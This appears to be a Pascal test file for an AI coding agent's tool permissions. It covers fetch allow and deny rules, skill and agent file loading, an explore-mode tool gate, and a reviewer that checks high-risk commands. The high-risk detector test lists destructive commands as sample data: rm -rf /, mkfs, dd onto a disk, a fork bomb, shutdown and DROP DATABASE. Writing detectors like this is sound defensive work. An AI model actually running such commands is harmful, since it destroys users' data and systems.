{ P2-111：转换器缺席文面单源直测（ConverterInvokeNilText，
  exec/net/tool 三腿生产同调：纯函数同参确定 + 字面全串三钉住；
  改词即三处生产 + 本腿同红） }
procedure TestConverterInvokeNilText;
begin
  CheckEqual(ConverterInvokeNilText('exec'),
    ConverterInvokeNilText('exec'),
    'converter wrapper deterministic');
  CheckEqual('converter: exec invoke is nil',
    ConverterInvokeNilText('exec'), 'exec leg pinned');
  CheckEqual('converter: net invoke is nil',
    ConverterInvokeNilText('net'), 'net leg pinned');
  CheckEqual('converter: tool invoke is nil',
    ConverterInvokeNilText('tool'), 'tool leg pinned');
end;

{ P2-112：注册表缺席文面单源直测（RegistryUnavailableDefaultText /
  RegistryUnavailableNilText，RequireRegistry 默认腿 + 四 Require*
  显式空守卫（空名裸形/具名双形）九腿生产同调：纯函数同参确定 +
  字面全串三钉住；改词即九处生产 + 本腿同红） }
procedure TestRegistryUnavailableText;
begin
  CheckEqual(RegistryUnavailableDefaultText,
    RegistryUnavailableDefaultText,
    'registry default wrapper deterministic');
  CheckEqual('tool registry unavailable: default registry is nil',
    RegistryUnavailableDefaultText, 'default leg pinned');
  CheckEqual('tool registry unavailable: registry is nil, name is empty',
    RegistryUnavailableNilText(''), 'empty-name leg pinned');
  CheckEqual('[ReadFile] tool registry unavailable: registry is nil',
    RegistryUnavailableNilText('ReadFile'), 'named leg pinned');
end;

{ P2-113：实例侧缺席文面单源直测（ToolInvalidNameText /
  ToolUnknownText / ToolBridgeSlotText，四 Require* 实例守卫空名四腿 +
  缺席四腿 + 窄槽桥接双腿十腿生产同调：纯函数同参确定 + 字面全串四钉住；
  改词即十处生产 + 本腿同红） }
procedure TestRegistryInstanceMissingText;
begin
  CheckEqual(ToolInvalidNameText,
    ToolInvalidNameText,
    'instance invalid-name wrapper deterministic');
  CheckEqual('invalid tool name: name is empty',
    ToolInvalidNameText, 'invalid-name leg pinned');
  CheckEqual('[ReadFile] unknown tool: not registered',
    ToolUnknownText('ReadFile'), 'unknown leg pinned');
  CheckEqual('[ReadFile] exec invoke not registered: use converters bridge',
    ToolBridgeSlotText('ReadFile', 'exec'), 'exec bridge leg pinned');
  CheckEqual('[ReadFile] net invoke not registered: use converters bridge',
    ToolBridgeSlotText('ReadFile', 'net'), 'net bridge leg pinned');
end;

{ wstools-explicit-cap：禁令优先于同层合法 + 门面注入收敛 ── }
{ 同一裁决面 Decide 放行后经 ToolCtxFromSlices 盖章的 TNetCtx 进窄主路须同语义
  放行（值面经 runtime 门面注入，不直调 Decide）；GitRepo=nil 时 GitStatus/
  GitDiff 具名 fail-closed（注入后由适配供给，门测只断 nil 拒绝面）。 }

procedure TestWsToolsFacadeInjection;
var
  Spec: TToolSpec;
  PermCtx: TPermissionContext;
  Decision: TPermissionDecision;
  FatCtx: TToolContext;
  ExecSlice: TExecCtx;
  NetSlice: TNetCtx;
  GitCtx: TToolContext;
  Doc: IJsonDocument;
  Input: TJsonValue;
  Res: TToolResult;
  Hold: IFetchTransport;
begin
  { 联网值面：Decide 放行 faces 经切片盖章的窄主路同语义放行 }
  PermCtx := DefaultPermissionContext;
  PermCtx.Profile := ppWorkspace;
  PermCtx.NetAllowlist := TStringArray.Create('example.com');
  PermCtx.CallInput := '{"url":"https://example.com/facade"}';
  ClearTools;
  try
    CheckTrue(RegisterPhase3Tools, 'register phase3');
    CheckTrue(FindToolSpec('FetchUrl', Spec), 'fetch spec found');
    Decision := Decide(Spec, PermCtx);
    CheckTrue(Decision.Allowed, 'decide allows: ' + Decision.Reason);
    { 经门面注入同构盖章：胖上下文盖章后经 ToolCtxFromSlices 投影（零拷贝），
      窄主路取 Net 切片；与 TestK3FetchDecideToInvoke 同裁决面，断窄路同语义 }
    FatCtx := Default(TToolContext);
    FatCtx.LogicalRoot := '/ws/fetch';
    FatCtx.NetAllowlist := Copy(PermCtx.NetAllowlist, 0, Length(PermCtx.NetAllowlist));
    FatCtx.NetDenylist := Copy(PermCtx.NetDenylist, 0, Length(PermCtx.NetDenylist));
    FatCtx.NetProfile := PermCtx.Profile;
    ExecSlice := ExecCtxFromToolCtx(FatCtx);
    NetSlice := NetCtxFromToolCtx(FatCtx);
    CheckTrue(FatCtx.NetProfile = NetSlice.NetProfile, 'profile stamped');
    CheckEqual(Int64(Length(FatCtx.NetAllowlist)), Int64(Length(NetSlice.NetAllowlist)), 'allowlist stamped');
    GFetchFakeObj := TFakeFetchTransport.Create;
    GFetchFake := GFetchFakeObj;
    Hold := GFetchFakeObj;
    try
      GFetchFakeObj.Body := 'facade body';
      SetFetchTransportFactory(@K3FetchFactory);
      try
        TryJsonParse('{"url":"https://example.com/facade"}', Doc);
        Input := Doc.Root;
        CheckTrue(ToolFetchUrl(NetSlice, Input, Res), 'narrow after stamp ok');
        CheckTrue(Pos('facade body', string(Res.Text)) > 0, 'body surfaces');
      finally
        SetFetchTransportFactory(nil);
      end;
    finally
      Hold := nil;
      GFetchFake := nil;
      GFetchFakeObj := nil;
    end;
  finally
    ClearTools;
  end;
  { git 句柄面：nil 即具名 fail-closed（注入前拒绝面；注入后由适配供给） }
  GitCtx := Default(TToolContext);
  GitCtx.LogicalRoot := '/tmp';
  GitCtx.GitRepo := nil;
  TryJsonParse('{}', Doc);
  Input := Doc.Root;
  CheckFalse(ToolGitStatus(GitCtx, Input, Res), 'nil repo status refused');
  CheckTrue(Pos('git repository', string(Res.Error)) > 0, 'status names repo');
  CheckFalse(ToolGitDiff(GitCtx, Input, Res), 'nil repo diff refused');
  CheckTrue(Pos('git repository', string(Res.Error)) > 0, 'diff names repo');
end;

procedure TestK3FetchCancelled;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Input: TJsonValue;
  Res: TToolResult;
  CS: ICancellationSource;
begin
  K3FetchCtx(Ctx);
  CS := CreateCancellationSource;
  CS.Cancel;
  Ctx.Cancel := CS.Token;
  try
    TryJsonParse('{"url":"https://example.com/doc"}', Doc);
    Input := Doc.Root;
    CheckFalse(ToolFetchUrl(Ctx, Input, Res), 'pre-cancelled refused');
    CheckTrue(Pos('cancelled', string(Res.Error)) > 0, 'cancel reason');
  finally
    Ctx.Cancel := nil;
  end;
end;

{ ── K3 诚实裁决→调用链：Decide 放行 faces 同一裁决面盖章的 Invoke 上下文，
  全程无测试后门（SetFetchTestAllowlist 已删除）；deny 列表与档位底线由
  入口门二次复核（defense in depth），与直连 FetchUrlAllowed 同语义 ── }

procedure TestK3FetchDecideToInvoke;
var
  Spec: TToolSpec;
  PermCtx: TPermissionContext;
  Decision: TPermissionDecision;
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Input: TJsonValue;
  Res: TToolResult;
  Hold: IFetchTransport;
begin
  ClearTools;
  try
    CheckTrue(RegisterPhase3Tools, 'register phase3');
    CheckTrue(FindToolSpec('FetchUrl', Spec), 'spec found');
    { 生产同构裁决面：workspace 档 + allowlist（镜像 BuildDefaultPermissionContext）；
      CallInput 必带（StrategyNet 从 CallInput 取 url，镜像 PrepareDecisionContext） }
    PermCtx := DefaultPermissionContext;
    PermCtx.Profile := ppWorkspace;
    PermCtx.NetAllowlist := TStringArray.Create('example.com');
    PermCtx.CallInput := '{"url":"https://example.com/decided"}';
    Decision := Decide(Spec, PermCtx);
    CheckTrue(Decision.Allowed, 'decide allows: ' + Decision.Reason);
    { Invoke 上下文由同一裁决面盖章（镜像 InjectToolContextPerTool） }
    Ctx := Default(TToolContext);
    Ctx.LogicalRoot := '/ws/fetch';
    Ctx.NetAllowlist := Copy(PermCtx.NetAllowlist, 0, Length(PermCtx.NetAllowlist));
    Ctx.NetDenylist := Copy(PermCtx.NetDenylist, 0, Length(PermCtx.NetDenylist));
    Ctx.NetProfile := PermCtx.Profile;
    GFetchFakeObj := TFakeFetchTransport.Create;
    GFetchFake := GFetchFakeObj;
    Hold := GFetchFakeObj;
    try
      GFetchFakeObj.Body := 'decided body';
      SetFetchTransportFactory(@K3FetchFactory);
      try
        TryJsonParse('{"url":"https://example.com/decided"}', Doc);
        Input := Doc.Root;
        CheckTrue(ToolFetchUrl(Ctx, Input, Res), 'invoke after decide ok');
        CheckTrue(Pos('decided body', string(Res.Text)) > 0, 'body surfaces');
      finally
        SetFetchTransportFactory(nil);
      end;
    finally
      Hold := nil;
      GFetchFake := nil;
      GFetchFakeObj := nil;
    end;
  finally
    ClearTools;
  end;
end;

procedure TestK3FetchDenyListRefused;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Input: TJsonValue;
  Res: TToolResult;
begin
  K3FetchCtx(Ctx);
  Ctx.NetDenylist := TStringArray.Create('example.com');
  TryJsonParse('{"url":"https://example.com/secret"}', Doc);
  Input := Doc.Root;
  CheckFalse(ToolFetchUrl(Ctx, Input, Res), 'denylisted refused');
  CheckTrue(Pos('denylist', string(Res.Error)) > 0, 'deny reason, got=' +
    Copy(string(Res.Error), 1, 120));
end;

procedure TestK3FetchReadOnlyRefused;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Input: TJsonValue;
  Res: TToolResult;
begin
  K3FetchCtx(Ctx);
  Ctx.NetProfile := ppReadOnly;
  TryJsonParse('{"url":"https://example.com/doc"}', Doc);
  Input := Doc.Root;
  CheckFalse(ToolFetchUrl(Ctx, Input, Res), 'read-only refused');
  CheckTrue(Pos('read-only', string(Res.Error)) > 0, 'profile reason, got=' +
    Copy(string(Res.Error), 1, 120));
end;

procedure TestK3FetchFullAccessBypass;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Input: TJsonValue;
  Res: TToolResult;
  Hold: IFetchTransport;
begin
  { full-access 显式放行到档位底线（与 FetchUrlAllowed 对称，不查 allowlist） }
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/ws/fetch';
  Ctx.NetProfile := ppFullAccess;
  GFetchFakeObj := TFakeFetchTransport.Create;
  GFetchFake := GFetchFakeObj;
  Hold := GFetchFakeObj;
  try
    GFetchFakeObj.Body := 'full body';
    SetFetchTransportFactory(@K3FetchFactory);
    try
      TryJsonParse('{"url":"https://anything.example/other"}', Doc);
      Input := Doc.Root;
      CheckTrue(ToolFetchUrl(Ctx, Input, Res), 'full-access bypasses allowlist');
    finally
      SetFetchTransportFactory(nil);
    end;
  finally
    Hold := nil;
    GFetchFake := nil;
    GFetchFakeObj := nil;
  end;
end;

procedure TestK3FetchConfiguredCaps;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Input: TJsonValue;
  Res: TToolResult;
  I: Integer;
  Hold: IFetchTransport;
begin
  { 上下文配置帽生效（镜像 runtime.fetch_timeout_ms/max_bytes 盖章）：
    无显式输入时传输拿到配置超时，超长正文按配置 max_bytes 截断 }
  K3FetchCtx(Ctx);
  Ctx.FetchTimeoutMs := 7777;
  Ctx.FetchMaxBytes := 50;
  GFetchFakeObj := TFakeFetchTransport.Create;
  GFetchFake := GFetchFakeObj;
  Hold := GFetchFakeObj;
  try
    SetLength(GFetchFakeObj.Body, 200);
    for I := 1 to 200 do
      GFetchFakeObj.Body[I] := 'y';
    SetFetchTransportFactory(@K3FetchFactory);
    try
      TryJsonParse('{"url":"https://example.com/doc"}', Doc);
      Input := Doc.Root;
      CheckTrue(ToolFetchUrl(Ctx, Input, Res), 'configured caps ok');
      CheckEqual(Int64(7777), GFetchFakeObj.LastTimeoutMs, 'ctx timeout reaches transport');
      CheckTrue(Pos('...[truncated: max_bytes reached]', string(Res.Text)) > 0,
        'ctx max_bytes truncates');
      { 显式输入优先于上下文配置 }
      TryJsonParse('{"url":"https://example.com/doc","timeout_ms":5000,"max_bytes":10}', Doc);
      Input := Doc.Root;
      CheckTrue(ToolFetchUrl(Ctx, Input, Res), 'explicit wins ok');
      CheckEqual(Int64(5000), GFetchFakeObj.LastTimeoutMs, 'explicit timeout wins');
    finally
      SetFetchTransportFactory(nil);
    end;
  finally
    Hold := nil;
    GFetchFake := nil;
    GFetchFakeObj := nil;
  end;
end;

{ ── 主程序 ──────────────────────────────────────────────────────────────── }

{ Wave 4 刀 15：SKILL.md 解析（纯函数） }
procedure TestSkillParseOk;
var
  N, D, B: string;
begin
  CheckTrue(ParseSkillFile('---'#10'name: reviewer'#10'description: reviews code'#10'---'#10#10'Be strict.'#10, N, D, B), 'parses');
  CheckEqual('reviewer', N, 'name');
  CheckEqual('reviews code', D, 'desc');
  CheckEqual('Be strict.'#10, B, 'body');
end;

procedure TestSkillParseShapes;
var
  N, D, B: string;
begin
  CheckFalse(ParseSkillFile('---'#10'description: no name'#10'---'#10'body'#10, N, D, B), 'name required');
  CheckFalse(ParseSkillFile('just text, no frontmatter', N, D, B), 'frontmatter required');
  CheckTrue(ParseSkillFile('---'#10'name: bare'#10'---'#10'Body only.'#10, N, D, B), 'desc optional');
  CheckEqual('', D, 'desc defaults empty');
  CheckEqual('Body only.'#10, B, 'body kept');
end;

{ ── K6.5：Agent 可移植定义 + checksum 缓存 ───────────────────────────── }

procedure TestAgentParse;
var
  D: TAgentDef;
begin
  CheckTrue(ParseAgentFile('---'#10'name: reviewer'#10'model: opus'#10'tools: Read, Grep'#10'---'#10#10'Be strict.'#10, D), 'parses');
  CheckEqual('reviewer', D.Name, 'name');
  CheckEqual('opus', D.Model, 'model');
  CheckEqual(2, Length(D.Tools), 'two tools');
  CheckEqual('Read', D.Tools[0], 'tool trimmed');
  CheckEqual('Grep', D.Tools[1], 'tool two');
  CheckTrue(D.Checksum <> '', 'checksum filled');
  CheckTrue(ParseAgentFile('---'#10'name: bare'#10'---'#10'Body.'#10, D), 'model/tools optional');
  CheckEqual('', D.Model, 'model defaults empty');
  CheckEqual(0, Length(D.Tools), 'tools default empty');
  CheckFalse(ParseAgentFile('---'#10'model: x'#10'---'#10'body'#10, D), 'name required');
  CheckFalse(ParseAgentFile('no frontmatter', D), 'frontmatter required');
end;

procedure WriteAgentFile(const ARoot, AName, AText: string);
begin
  MkdirAll(PathJoin(ARoot, AName), PermDirDefault);
  WriteFileText(PathJoin(PathJoin(ARoot, AName), SKILL_FILE), AText,
    PermDefault);
end;

{ P2-157：skill/agent装配文本单源直测（叶常量九件唯一文本环；
  LoadSkillBody 四腿 + LoadAgentBody 五腿生产同词消费：纯函数同参确定 +
  字面全串九钉住 + 真路七腿等值；读失败两腿为异常注入面，仅字面钉住；
  改词即九处生产 + 本腿同红） }
procedure TestSkillAgentTextsSingleSource;
var
  M: TSkillMeta;
  Ms: TSkillMetaArray;
  Body, Err, Big: string;
  Def: TAgentDef;
  R, R2: string;
  I: Integer;
begin
  CheckEqual(SkillFileMissingText('demo'),
    SkillFileMissingText('demo'),
    'skill missing wrapper deterministic');
  CheckEqual('skill file missing: demo',
    SkillFileMissingText('demo'), 'skill missing leg pinned');
  CheckEqual('skill read failed: demo',
    SkillReadFailedText('demo'), 'skill read-failed leg pinned');
  CheckEqual('skill too large: demo',
    SkillTooLargeText('demo'), 'skill too-large leg pinned');
  CheckEqual('skill parse failed: demo',
    SkillParseFailedText('demo'), 'skill parse-failed leg pinned');
  CheckEqual('unknown agent: ghost',
    UnknownAgentText('ghost'), 'unknown-agent leg pinned');
  CheckEqual('agent file missing: demo',
    AgentFileMissingText('demo'), 'agent missing leg pinned');
  CheckEqual('agent read failed: demo',
    AgentReadFailedText('demo'), 'agent read-failed leg pinned');
  CheckEqual('agent too large: demo',
    AgentTooLargeText('demo'), 'agent too-large leg pinned');
  CheckEqual('agent parse failed: demo',
    AgentParseFailedText('demo'), 'agent parse-failed leg pinned');
  M.Name := 'ghost-skill';
  M.Description := '';
  M.Source := ssProject;
  M.Dir := PathJoin2(GetTempDir, 'code888-p157-never-here-' + IntToStr(GetTickCount64));
  CheckFalse(LoadSkillBody(M, Body, Err), 'skill missing false');
  CheckEqual(SkillFileMissingText('ghost-skill'), Err, 'true-path skill missing leg equal');
  R := MakeTmpDir + '-p157-' + IntToStr(GetTickCount64);
  MkdirAll(R, PermDirDefault);
  MkdirAll(PathJoin(PathJoin(R, '.code888/skills'), 'badskill'), PermDirDefault);
  WriteFileText(PathJoin(PathJoin(PathJoin(R, '.code888/skills'), 'badskill'), SKILL_FILE),
    'plain text, no frontmatter'#10, PermDefault);
  M.Name := 'badskill';
  M.Dir := PathJoin(PathJoin(R, '.code888/skills'), 'badskill');
  CheckFalse(LoadSkillBody(M, Body, Err), 'skill parse-failed false');
  CheckEqual(SkillParseFailedText('badskill'), Err, 'true-path skill parse leg equal');
  R2 := MakeTmpDir + '-p157b-' + IntToStr(GetTickCount64);
  MkdirAll(R2, PermDirDefault);
  Big := '---'#10'name: bigskill'#10'---'#10#10;
  for I := 1 to 70000 do
    Big := Big + 'x';
  WriteAgentFile(PathJoin(R2, '.code888/skills'), 'bigskill', Big);
  M.Name := 'bigskill';
  M.Dir := PathJoin(PathJoin(R2, '.code888/skills'), 'bigskill');
  CheckFalse(LoadSkillBody(M, Body, Err), 'skill too-large false');
  CheckEqual(SkillTooLargeText('bigskill'), Err, 'true-path skill too-large leg equal');
  SetLength(Ms, 0);
  AgentCacheClear;
  try
    CheckFalse(LoadAgentBody(Ms, 'ghost-agent', Def, Err), 'unknown agent false');
    CheckEqual(UnknownAgentText('ghost-agent'), Err, 'true-path unknown leg equal');
    SetLength(Ms, 1);
    Ms[0].Name := 'gone-agent';
    Ms[0].Description := '';
    Ms[0].Source := ssProject;
    Ms[0].Dir := PathJoin2(GetTempDir, 'code888-p157-never-here2-' + IntToStr(GetTickCount64));
    CheckFalse(LoadAgentBody(Ms, 'gone-agent', Def, Err), 'agent missing false');
    CheckEqual(AgentFileMissingText('gone-agent'), Err, 'true-path agent missing leg equal');
    R := MakeTmpDir + '-p157c-' + IntToStr(GetTickCount64);
  MkdirAll(R, PermDirDefault);
  WriteAgentFile(PathJoin(R, '.code888/skills'), 'badagent', 'plain text, no frontmatter'#10);
    Ms[0].Name := 'badagent';
    Ms[0].Dir := PathJoin(PathJoin(R, '.code888/skills'), 'badagent');
    CheckFalse(LoadAgentBody(Ms, 'badagent', Def, Err), 'agent parse-failed false');
    CheckEqual(AgentParseFailedText('badagent'), Err, 'true-path agent parse leg equal');
    R2 := MakeTmpDir + '-p157d-' + IntToStr(GetTickCount64);
  MkdirAll(R2, PermDirDefault);
  Big := '---'#10'name: bigagent'#10'---'#10#10;
    for I := 1 to 70000 do
      Big := Big + 'x';
    WriteAgentFile(PathJoin(R2, '.code888/skills'), 'bigagent', Big);
    Ms[0].Name := 'bigagent';
    Ms[0].Dir := PathJoin(PathJoin(R2, '.code888/skills'), 'bigagent');
    CheckFalse(LoadAgentBody(Ms, 'bigagent', Def, Err), 'agent too-large false');
    CheckEqual(AgentTooLargeText('bigagent'), Err, 'true-path agent too-large leg equal');
  finally
    AgentCacheClear;
  end;
end;

procedure TestAgentLoadCache;
var
  R: string;
  Ms: TSkillMetaArray;
  A, B: TAgentDef;
  Err: string;
begin
  R := MakeTmpDir + '-k65-' + IntToStr(GetTickCount64);
  MkdirAll(R, PermDirDefault);
  WriteAgentFile(PathJoin(R, '.code888/skills'), 'reviewer',
    '---'#10'name: reviewer'#10'model: opus'#10'tools: Read, Grep'#10'---'#10#10'Be strict.'#10);
  Ms := DiscoverSkills(R, '');
  AgentCacheClear;
  try
    CheckTrue(LoadAgentBody(Ms, 'reviewer', A, Err), 'load ok: ' + Err);
    CheckEqual('reviewer', A.Name, 'name carried');
    CheckEqual('opus', A.Model, 'model carried');
    CheckEqual(2, Length(A.Tools), 'tools carried');
    CheckTrue(A.Checksum <> '', 'checksum carried');
    CheckEqual(0, AgentCacheHits, 'first load parses');
    CheckEqual(1, AgentCacheParses, 'one parse');
    { 双宿主一致：TUI 与 headless 经同一装配入口（Find+Load），结果同值 }
    CheckTrue(LoadAgentBody(Ms, 'reviewer', B, Err), 'second load ok');
    CheckEqual(1, AgentCacheHits, 'cache hit');
    CheckEqual(1, AgentCacheParses, 'zero reparse on hit');
    CheckEqual(A.Checksum, B.Checksum, 'dual-host same checksum');
    CheckEqual(A.Body, B.Body, 'dual-host same body');
    CheckEqual(A.Model, B.Model, 'dual-host same model');
    CheckFalse(LoadAgentBody(Ms, 'ghost', B, Err), 'unknown false');
    CheckTrue(Pos('unknown agent', Err) > 0, 'named error');
  finally
    AgentCacheClear;
  end;
end;

procedure WriteSkillFile(const ARoot, AName, ADesc, ABody: string);
begin
  MkdirAll(PathJoin(ARoot, AName), PermDirDefault);
  WriteFileText(PathJoin(PathJoin(ARoot, AName), SKILL_FILE),
    '---'#10'name: ' + AName + #10'description: ' + ADesc + #10'---'#10#10 + ABody + #10,
    PermDefault);
end;

{ 技能测试隔离目录（MakeTmpDir 精度毫秒，同 ms 连调会撞车复用） }
var
  SkillTmpSeq: Integer = 0;

function MakeSkillTmp: string;
begin
  Inc(SkillTmpSeq);
  Result := MakeTmpDir + '-k15-' + IntToStr(SkillTmpSeq);
  MkdirAll(Result, PermDirDefault);
end;

{ Wave 4 刀 15：双源发现（项目优先 + 全局 + 缺失容忍） }
procedure TestSkillDiscover;
var
  R, G: string;
  Ms: TSkillMetaArray;
  M: TSkillMeta;
begin
  R := MakeSkillTmp;
  G := MakeSkillTmp;
  WriteSkillFile(PathJoin(R, '.code888/skills'), 'alpha', 'first', 'Do A.');
  WriteSkillFile(PathJoin(R, '.code888/skills'), 'beta', 'second', 'Do B.');
  WriteSkillFile(PathJoin(G, '.code888/skills'), 'gamma', 'third', 'Do C.');
  Ms := DiscoverSkills(R, G);
  CheckEqual(Int64(3), Int64(Length(Ms)), 'three skills');
  CheckTrue(FindSkill(Ms, 'alpha', M), 'find alpha');
  CheckTrue(M.Source = ssProject, 'alpha project');
  CheckTrue(FindSkill(Ms, 'GAMMA', M), 'case-insensitive find');
  CheckTrue(M.Source = ssGlobal, 'gamma global');
  CheckTrue(FindSkill(Ms, 'beta', M), 'find beta');
  CheckEqual('second', M.Description, 'desc kept');
end;

procedure TestSkillDiscoverDedup;
var
  R, G: string;
  Ms: TSkillMetaArray;
  M: TSkillMeta;
begin
  R := MakeSkillTmp;
  G := MakeSkillTmp;
  WriteSkillFile(PathJoin(R, '.code888/skills'), 'same', 'project one', 'P.');
  WriteSkillFile(PathJoin(G, '.code888/skills'), 'same', 'global one', 'G.');
  Ms := DiscoverSkills(R, G);
  CheckEqual(Int64(1), Int64(Length(Ms)), 'deduped');
  CheckTrue(FindSkill(Ms, 'same', M), 'found');
  CheckTrue(M.Source = ssProject, 'project wins');
  CheckEqual('project one', M.Description, 'project desc');
  Ms := DiscoverSkills(PathJoin2(GetTempDir, 'code888-k15-never-here'), '');
  CheckEqual(Int64(0), Int64(Length(Ms)), 'missing roots empty');
end;

{ Wave 4 刀 15：skill 工具调用 }
procedure TestSkillToolOk;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Res: TToolResult;
  R: string;
begin
  R := MakeSkillTmp;
  WriteSkillFile(PathJoin(R, '.code888/skills'), 'reviewer', 'reviews code', 'Be strict.');
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := R;
  TryJsonParse('{"name":"reviewer"}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  CheckTrue(ToolSkill(Ctx, Doc.Root, Res), 'skill ok');
  CheckTrue(Res.Ok, 'result ok');
  CheckTrue(Pos('# reviewer (project)', Res.Text) > 0, 'header');
  CheckTrue(Pos('Be strict.', Res.Text) > 0, 'body');
end;

procedure TestSkillToolErrors;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Res: TToolResult;
begin
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := MakeSkillTmp;
  TryJsonParse('{"name":"nope"}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  CheckFalse(ToolSkill(Ctx, Doc.Root, Res), 'unknown fails');
  CheckTrue(Pos('unknown skill', Res.Error) > 0, 'unknown named');
  TryJsonParse('{}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  CheckFalse(ToolSkill(Ctx, Doc.Root, Res), 'missing name fails');
end;

{ P2-158：skill调用文本单源直测（叶常量三件唯一文本环；
  ToolSkill 缺名/空名/未知三腿生产同词消费：纯函数同参确定 +
  字面全串三钉住 + 真路三腿含入落面（Res.Error 经 MakeErrResultCtx 带调用
  上下文包装，断纯函数全串含入；改词即三处生产 + 本腿同红） }
procedure TestSkillCallTextsSingleSource;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Res: TToolResult;
begin
  CheckEqual(SkillNameMissingText,
    SkillNameMissingText,
    'skill missing wrapper deterministic');
  CheckEqual('missing required field: name',
    SkillNameMissingText, 'missing leg pinned');
  CheckEqual('name must not be empty',
    SkillNameEmptyText, 'empty leg pinned');
  CheckEqual('unknown skill: nope',
    UnknownSkillText('nope'), 'unknown leg pinned');
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := MakeSkillTmp;
  TryJsonParse('{"name":"nope"}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  CheckFalse(ToolSkill(Ctx, Doc.Root, Res), 'unknown fails');
  CheckTrue(Pos(UnknownSkillText('nope'), Res.Error) > 0, 'true-path unknown leg surfaces');
  TryJsonParse('{}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  CheckFalse(ToolSkill(Ctx, Doc.Root, Res), 'missing name fails');
  CheckTrue(Pos(SkillNameMissingText, Res.Error) > 0, 'true-path missing leg surfaces');
  TryJsonParse('{"name":"  "}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  CheckFalse(ToolSkill(Ctx, Doc.Root, Res), 'empty name fails');
  CheckTrue(Pos(SkillNameEmptyText, Res.Error) > 0, 'true-path empty leg surfaces');
end;

{ Wave 4 刀 15：explore 分级门（比 plan 更严：连 plan/todo 落笔也拒） }
procedure TestExploreGate;
var
  Spec: TToolSpec;
  Reason: string;
begin
  CheckTrue(RegisterPhase3Tools, 'register phase 3');
  CheckTrue(FindToolSpec(TOOL_READFILE, Spec), 'find ReadFile spec');
  CheckTrue(ExploreAllowsTool(TOOL_READFILE, Spec, Reason), 'read allowed');
  CheckTrue(FindToolSpec(TOOL_GREP, Spec), 'find Grep spec');
  CheckTrue(ExploreAllowsTool(TOOL_GREP, Spec, Reason), 'grep allowed');
  CheckTrue(FindToolSpec(TOOL_EXEC, Spec), 'find Exec spec');
  CheckFalse(ExploreAllowsTool(TOOL_EXEC, Spec, Reason), 'exec denied');
  CheckTrue(FindToolSpec(TOOL_WRITEFILE, Spec), 'find WriteFile spec');
  CheckFalse(ExploreAllowsTool(TOOL_WRITEFILE, Spec, Reason), 'no plans exception');
  CheckTrue(FindToolSpec(TOOL_PLAN, Spec), 'find plan spec');
  CheckFalse(ExploreAllowsTool(TOOL_PLAN, Spec, Reason), 'plan denied in explore');
  CheckTrue(FindToolSpec(TOOL_RUN_AGENT, Spec), 'find run_agent spec');
  CheckFalse(ExploreAllowsTool(TOOL_RUN_AGENT, Spec, Reason), 'nested denied');
  CheckTrue(Reason <> '', 'deny reason set');
  ClearTools;
end;

{ Wave 4 刀 14：D35 高风险判定矩阵（纯函数） }
procedure TestHighRiskMatrix;
begin
  CheckTrue(IsHighRiskCommand('rm -rf /tmp/x'), 'rm -rf');
  CheckTrue(IsHighRiskCommand('sudo rm -fr /'), 'rm -fr');
  CheckTrue(IsHighRiskCommand('  RM -RF /  '), 'case+space tolerant');
  CheckTrue(IsHighRiskCommand('mkfs.ext4 /dev/sda1'), 'mkfs');
  CheckTrue(IsHighRiskCommand('dd if=/dev/zero of=/dev/sda'), 'dd of=');
  CheckTrue(IsHighRiskCommand(':(){:|:&};:'), 'forkbomb');
  CheckTrue(IsHighRiskCommand('shutdown -h now'), 'shutdown');
  CheckTrue(IsHighRiskCommand('DROP DATABASE prod'), 'drop database upper');
  CheckFalse(IsHighRiskCommand('ls -la'), 'ls benign');
  CheckFalse(IsHighRiskCommand('echo hello'), 'echo benign');
  CheckFalse(IsHighRiskCommand('rm -i one.txt'), 'rm -i benign');
  CheckFalse(IsHighRiskCommand('dd if=/dev/zero bs=1M count=1'), 'dd w/o of benign');
  CheckFalse(IsHighRiskCommand(''), 'empty benign');
end;

{ Wave 4 刀 14：D35 verdict 保守解析（APPROVE 开头才过） }
procedure TestReviewVerdict;
begin
  CheckTrue(ParseReviewVerdict('APPROVE'), 'bare approve');
  CheckTrue(ParseReviewVerdict('  approve: looks safe'), 'case+reason');
  CheckTrue(ParseReviewVerdict('APPROVE'#10'second line'), 'extra lines ok');
  CheckFalse(ParseReviewVerdict('REJECT: too dangerous'), 'reject');
  CheckFalse(ParseReviewVerdict(''), 'empty');
  CheckFalse(ParseReviewVerdict('maybe, let me think'), 'hedge');
  CheckFalse(ParseReviewVerdict('APPROVAL PENDING'), 'approval-prefix is not approve');
end;

type
  TFakeReviewer = class
    Approve: Boolean;
    Fail: Boolean;
    Called: Integer;
    LastCmd: string;
    function Review(const ACmd: string; out AApproved: Boolean): Boolean;
  end;

function TFakeReviewer.Review(const ACmd: string; out AApproved: Boolean): Boolean;
begin
  Inc(Called);
  LastCmd := ACmd;
  AApproved := Approve;
  Result := not Fail;
end;

function ReviewCtx(const R: TFakeReviewer; AFlag: Boolean): TToolContext;
begin
  Result := Default(TToolContext);
  Result.LogicalRoot := '/tmp';
  Result.ReviewHighRisk := AFlag;
  if R <> nil then
    Result.OnReviewCommand := @R.Review;
end;

{ Wave 4 刀 14：D35 高风险无通道 fail-closed（不执行） }
procedure TestExecHighRiskNoReviewer;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Res: TToolResult;
begin
  Ctx := ReviewCtx(nil, True);
  TryJsonParse('{"command":"rm -rf /tmp/x"}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  CheckFalse(ToolExec(Ctx, Doc.Root, Res), 'blocked');
  CheckFalse(Res.Ok, 'result not ok');
